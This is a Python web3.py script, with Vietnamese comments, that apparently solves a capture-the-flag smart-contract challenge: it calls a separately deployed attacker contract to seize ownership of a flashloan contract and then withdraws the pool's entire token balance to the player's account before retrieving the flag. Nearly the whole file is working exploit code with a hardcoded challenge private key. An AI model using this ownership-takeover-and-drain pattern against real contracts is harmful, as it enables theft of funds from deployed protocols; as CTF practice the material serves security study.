from web3 import Web3
from web3.middleware import ExtraDataToPOAMiddleware

# 1. Khởi tạo Web3 provider với RPC URL của bạn (thay bằng Secret Note của bạn)
RPC_URL = "http://web3.midnightflag.fr:13337/rpc/7634faf97023ef36969b02b650e23fde947e29b637957684"
w3 = Web3(Web3.HTTPProvider(RPC_URL))

# Inject middleware nếu chain xài PoA (rất phổ biến trong CTF)
w3.middleware_onion.inject(ExtraDataToPOAMiddleware, layer=0)

if w3.is_connected():
    print("✅ Đã kết nối tới RPC!")
else:
    print("❌ Không thể kết nối. Kiểm tra lại RPC URL.")
    exit()

# 2. Thông tin tài khoản
PLAYER_ADDR = Web3.to_checksum_address("0x7c841dB7d98ABfda98224CFAFE0093e3a633938f")
PRIVATE_KEY = "0x9cc836aaf769384ac292d7cd23dd3ea248aaa0a9685d18df4818848f3f01bed5"

FLASHLOAN_ADDR = Web3.to_checksum_address("0xF2001c21c0745d3b3569D7238dAe6a858bCD0f69")
TOKEN_ADDR = Web3.to_checksum_address("0x22c2c3F8594F0569D01b1A9614fd4e5435E1E8cC")
SETUP_ADDR = Web3.to_checksum_address("0xcEC22a87Db73e8BC0D10CFaDeb141c8b927B22c2")

# Khai báo ABI cơ bản để tương tác
flashloan_abi = [
    {"inputs":[],"name":"cancelRequest","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[{"internalType":"uint256","name":"amount","type":"uint256"}],"name":"withdraw","outputs":[],"stateMutability":"nonpayable","type":"function"}
]
flashloan = w3.eth.contract(address=FLASHLOAN_ADDR, abi=flashloan_abi)

token_abi = [
    {"inputs":[{"internalType":"address","name":"account","type":"address"}],"name":"balanceOf","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function"},
    {"inputs":[{"internalType":"address","name":"to","type":"address"},{"internalType":"uint256","name":"amount","type":"uint256"}],"name":"transfer","outputs":[{"internalType":"bool","name":"","type":"bool"}],"stateMutability":"nonpayable","type":"function"}
]
token = w3.eth.contract(address=TOKEN_ADDR, abi=token_abi)

# Hàm gửi transaction helper (dành cho Web3 v7)
def send_tx(tx_build):
    tx_build['nonce'] = w3.eth.get_transaction_count(PLAYER_ADDR)
    signed_tx = w3.eth.account.sign_transaction(tx_build, PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)  # Chú ý rawTransaction -> raw_transaction trong v7
    print(f"⌛ Đang chờ tx: {tx_hash.hex()}")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    print(f"✅ Tx hoàn tất: {receipt.status}")
    return receipt

print(f"💰 Số dư ban đầu: {token.functions.balanceOf(PLAYER_ADDR).call() / 1e18} Tokens")

# (LƯU Ý QUAN TRỌNG): Vì việc trả lại flashloan 110,000 là không thể, 
# hướng đi chính xác là bạn gọi trực tiếp hàm buyowner và dùng một mẹo nhỏ
# Ở đây chúng ta giả sử bạn đã deploy Attacker contract ở trên bằng Remix và có địa chỉ.
# Thay thế ATTACKER_ADDR bằng địa chỉ hợp đồng bạn đã deploy
ATTACKER_ADDR = Web3.to_checksum_address("0x_YOUR_DEPLOYED_ATTACKER_ADDRESS")
attacker_abi = [
    {"inputs":[],"name":"attack","outputs":[],"stateMutability":"nonpayable","type":"function"}
]
attacker = w3.eth.contract(address=ATTACKER_ADDR, abi=attacker_abi)

# 3. Kích hoạt tấn công
print("🚀 Đang chạy script tấn công...")
tx = attacker.functions.attack().build_transaction({
    'from': PLAYER_ADDR,
    'gas': 3000000,
    'gasPrice': w3.eth.gas_price
})
send_tx(tx)

# 4. Sau khi Attacker chạy xong và set bạn làm owner, bạn tự gọi withdraw để rút sạch
print("💸 Rút toàn bộ token khỏi Flashloan...")
pool_balance = token.functions.balanceOf(FLASHLOAN_ADDR).call()
tx2 = flashloan.functions.withdraw(pool_balance).build_transaction({
    'from': PLAYER_ADDR,
    'gas': 500000,
    'gasPrice': w3.eth.gas_price
})
send_tx(tx2)

print(f"🏆 Số dư cuối cùng: {token.functions.balanceOf(PLAYER_ADDR).call() / 1e18} Tokens")
print("🎉 Đã solve thành công. Quay lại nc menu gõ 3 để nhận cờ (flag)!")